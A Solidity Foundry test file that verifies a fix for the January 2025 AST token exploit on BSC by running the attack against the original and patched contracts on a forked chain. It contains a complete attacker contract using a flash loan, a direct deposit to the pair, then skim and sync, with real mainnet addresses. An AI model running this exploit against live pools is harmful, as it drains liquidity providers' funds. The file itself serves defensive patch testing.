// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the AST token exploit (BSC, 2025-01-21).
//
// The fix (patch/fix.diff): when AST leaving the BUSD/AST pair is classified as a
// liquidity removal, _transfer() credits the recipient and burns from the recipient
// (_burn(to, amount)) instead of _burn(from, amount), which debited the pair a second
// time. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/sol1/ASTToken.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-01-Ast_exp --match-path test/Ast_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IASTLike is IERC20Like {
    function lastBalance(address) external view returns (uint256);
}

interface IPairLike {
    function skim(address to) external;
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IV3PoolLike {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

address constant AST = 0xc10E0319337c7F83342424Df72e73a70A29579B2;
address constant BUSD = 0x55d398326f99059fF775485246999027B3197955;
address constant PAIR = 0x5ffEc8523A42BE78B1Ad1244fA526f14B64bA47a; // token0 = BUSD, token1 = AST
address constant V3POOL = 0x36696169C63e42cd08ce11f5deeBbCeBae652050;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant PROXY = 0xc8B9817eB65B7d7e85325f23A60D5839d14F9Ce4;

/// The attack from test/Ast_exp.sol (testExploit + pancakeV3FlashCallback), moved into
/// its own contract so it can run against both versions. Same calls, same amounts.
contract AstAttacker {
    uint256 constant busd_amount = 30_000_000 * 1e18;

    function run() external {
        IV3PoolLike(V3POOL).flash(address(this), busd_amount, 0, abi.encode(busd_amount));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes memory data) external {
        IERC20Like(BUSD).approve(ROUTER, type(uint256).max);
        IERC20Like(AST).approve(ROUTER, type(uint256).max);
        IERC20Like(PAIR).approve(ROUTER, type(uint256).max);

        address[] memory path1 = new address[](2);
        path1[0] = BUSD;
        path1[1] = AST;
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            busd_amount, 0, path1, PROXY, block.timestamp
        );

        uint256 lpAstAmount = IERC20Like(AST).balanceOf(PAIR) - 1;
        IERC20Like(BUSD).transfer(PAIR, 1 * 1e18);
        IERC20Like(AST).transfer(PAIR, lpAstAmount);

        IPairLike(PAIR).skim(address(this));
        IPairLike(PAIR).sync();

        address[] memory path2 = new address[](2);
        path2[0] = AST;
        path2[1] = BUSD;
        uint256 astAmount = IERC20Like(AST).balanceOf(address(this));
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            astAmount, 0, path2, address(this), block.timestamp
        );

        (uint256 amount) = abi.decode(data, (uint256));
        IERC20Like(BUSD).transfer(msg.sender, amount + fee0);
    }
}

contract AstPatchTest is Test {
    using stdStorage for StdStorage;

    string constant PATCHED_RUNTIME = "patch/runtime/0xc10e0319337c7f83342424df72e73a70a29579b2.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 45_964_639);
        vm.label(AST, "AST");
        vm.label(BUSD, "BUSD");
        vm.label(PAIR, "BUSD_AST_Pair");
        vm.label(V3POOL, "PancakeV3Pool");
        vm.label(ROUTER, "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(AST, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (AstAttacker attacker) {
        attacker = new AstAttacker();
        // Same seed as ContractTest.setUp(): 1 BUSD + 7 AST.
        deal(BUSD, address(attacker), 1 * 1e18);
        deal(AST, address(attacker), 7 * 1e18);
    }

    function _pairBusd() internal view returns (uint256) {
        return IERC20Like(BUSD).balanceOf(PAIR);
    }

    /// Control: on the original AST the attack drains the pair's BUSD.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairBusdBefore = _pairBusd();
        AstAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = IERC20Like(BUSD).balanceOf(address(attacker)) - 1e18;
        emit log_named_decimal_uint("vulnerable: pair BUSD before", pairBusdBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSD after", _pairBusd(), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (BUSD)", profit, 18);
        assertGt(profit, 65_000e18, "vulnerable AST lets the attacker drain the pair");
        assertLt(_pairBusd(), 1e18, "pair BUSD drained");
    }

    /// Patched AST: the same attack reverts at the flash-loan repayment and the pair keeps its BUSD.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairBusdBefore = _pairBusd();
        uint256 pairAstBefore = IERC20Like(AST).balanceOf(PAIR);
        (uint112 r0Before, uint112 r1Before,) = IPairLike(PAIR).getReserves();
        AstAttacker attacker = _newAttacker();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        (uint112 r0, uint112 r1,) = IPairLike(PAIR).getReserves();
        emit log_named_decimal_uint("patched: pair BUSD before/after", pairBusdBefore, 18);
        emit log_named_decimal_uint("patched: pair AST  before/after", pairAstBefore, 18);
        assertEq(_pairBusd(), pairBusdBefore, "pair keeps its BUSD");
        assertEq(IERC20Like(AST).balanceOf(PAIR), pairAstBefore, "pair keeps its AST");
        assertEq(r0, r0Before, "reserve0 unchanged");
        assertEq(r1, r1Before, "reserve1 unchanged");
        assertEq(IERC20Like(BUSD).balanceOf(address(attacker)), 1e18, "attacker keeps only its 1 BUSD seed");
    }

    /// Patched AST, the attack's key step on its own: skim() after the direct deposit no
    /// longer burns the pool's reserve. The pair's AST balance stays equal to its reserve.
    function test_patched_skimNoLongerBurnsReserve() public {
        _applyPatch();
        AstAttacker attacker = _newAttacker();
        (, uint112 astReserve,) = IPairLike(PAIR).getReserves();
        uint256 supplyBefore = IERC20Like(AST).totalSupply();

        // Credit a phantom "add" exactly as the attack does: 1 BUSD, then AST, straight to the pair.
        vm.startPrank(address(attacker));
        IERC20Like(BUSD).transfer(PAIR, 1e18);
        IERC20Like(AST).transfer(PAIR, 6e18);
        vm.stopPrank();
        assertGt(IASTLike(AST).lastBalance(address(attacker)), 0, "phantom credit still recorded");

        IPairLike(PAIR).skim(address(attacker)); // AST leg is still classified as a removal
        IPairLike(PAIR).sync();
        (, uint112 astReserveAfter,) = IPairLike(PAIR).getReserves();

        emit log_named_decimal_uint("patched: AST reserve before", astReserve, 18);
        emit log_named_decimal_uint("patched: AST reserve after skim+sync", astReserveAfter, 18);
        assertEq(astReserveAfter, astReserve, "skim+sync leaves the AST reserve intact");
        assertEq(IERC20Like(AST).balanceOf(PAIR), astReserve, "pair balance == reserve");
        // The deposit counted as a liquidity add (no sell fee), so the skimmed surplus is the full
        // 6 AST; it is destroyed once: total supply drops by exactly 6 AST.
        assertEq(supplyBefore - IERC20Like(AST).totalSupply(), 6e18, "burned once");
    }

    /// A real liquidity removal (LP credited earlier, LP tokens already sent back to the pair):
    /// the AST the pair pays out is burned exactly once, as AST intends; the pair loses only that.
    function test_patched_liquidityRemovalBurnsOnce() public {
        _applyPatch();
        (uint256 pairDebit, uint256 burned, uint256 lpGot, uint256 lastAfter) = _simulateRemoval();
        assertEq(pairDebit, 1e18, "pair debited once");
        assertEq(burned, 1e18, "removed AST burned");
        assertEq(lpGot, 0, "remover gets no AST (token design)");
        assertEq(lastAfter, 0, "LP record reset");
    }

    /// Control for the removal path: the original code debits the pair twice.
    function test_vulnerable_removalDebitsPairTwice() public {
        (uint256 pairDebit, uint256 burned,,) = _simulateRemoval();
        assertEq(pairDebit, 2e18, "original code takes the amount from the pair twice");
        assertEq(burned, 1e18);
    }

    function _simulateRemoval() internal returns (uint256 pairDebit, uint256 burned, uint256 lpGot, uint256 lastAfter) {
        address lp = makeAddr("lp");
        // The LP was credited by checkLiquidityAdd when it added liquidity, and has just
        // sent its LP tokens back to the pair for the burn (its LP balance is 0).
        stdstore.target(AST).sig("lastBalance(address)").with_key(lp).checked_write(uint256(1e15));
        uint256 pairBefore = IERC20Like(AST).balanceOf(PAIR);
        uint256 supplyBefore = IERC20Like(AST).totalSupply();
        vm.prank(PAIR); // the pair's burn() paying out the AST side
        IERC20Like(AST).transfer(lp, 1e18);
        pairDebit = pairBefore - IERC20Like(AST).balanceOf(PAIR);
        burned = supplyBefore - IERC20Like(AST).totalSupply();
        lpGot = IERC20Like(AST).balanceOf(lp);
        lastAfter = IASTLike(AST).lastBalance(lp);
    }

    /// Ordinary trading still works on the patched token: buy AST with BUSD, sell it back.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(BUSD, user, 1_000e18);
        address[] memory buy = new address[](2);
        buy[0] = BUSD;
        buy[1] = AST;
        address[] memory sell = new address[](2);
        sell[0] = AST;
        sell[1] = BUSD;

        vm.startPrank(user);
        IERC20Like(BUSD).approve(ROUTER, type(uint256).max);
        IERC20Like(AST).approve(ROUTER, type(uint256).max);
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000e18, 0, buy, user, block.timestamp);
        uint256 astBought = IERC20Like(AST).balanceOf(user);
        IRouterLike(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(astBought / 2, 0, sell, user, block.timestamp);
        vm.stopPrank();

        uint256 busdBack = IERC20Like(BUSD).balanceOf(user);
        emit log_named_decimal_uint("patched: AST bought for 1000 BUSD", astBought, 18);
        emit log_named_decimal_uint("patched: BUSD back for half of it", busdBack, 18);
        assertGt(astBought, 0, "buy delivers AST");
        assertGt(busdBack, 400e18, "sell pays BUSD");
        assertLt(busdBack, 500e18, "sell pays less than half (fees, price impact)");
        (uint112 r0, uint112 r1,) = IPairLike(PAIR).getReserves();
        assertEq(IERC20Like(BUSD).balanceOf(PAIR), r0, "BUSD reserve in sync");
        assertEq(IERC20Like(AST).balanceOf(PAIR), r1, "AST reserve in sync");
    }
}
